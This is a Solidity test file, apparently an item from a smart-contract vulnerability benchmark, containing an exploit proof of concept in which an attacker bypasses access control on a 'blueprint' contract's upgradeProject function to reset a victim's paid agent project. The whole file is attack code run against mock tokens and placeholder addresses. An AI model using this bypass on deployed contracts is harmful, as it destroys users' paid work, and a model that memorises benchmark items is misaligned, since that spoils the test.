// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_153_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Admin configures payment token and create-agent cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim creates an active agent deployment request
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        vm.prank(victim);
        blueprint.createAgentWithToken(projectId, base64Proposal, dummyAddress, serverURL, address(mockToken));

        (, , bytes32[] memory beforeIds) = blueprint.getProjectInfo(projectId);
        assertEq(beforeIds.length, 1, "project not active");

        // Attacker bypasses access control to reset the project
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", projectId);
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, , bytes32[] memory afterIds) = blueprint.getProjectInfo(projectId);
        assertEq(afterIds.length, 0, "project not reset");
    }
}
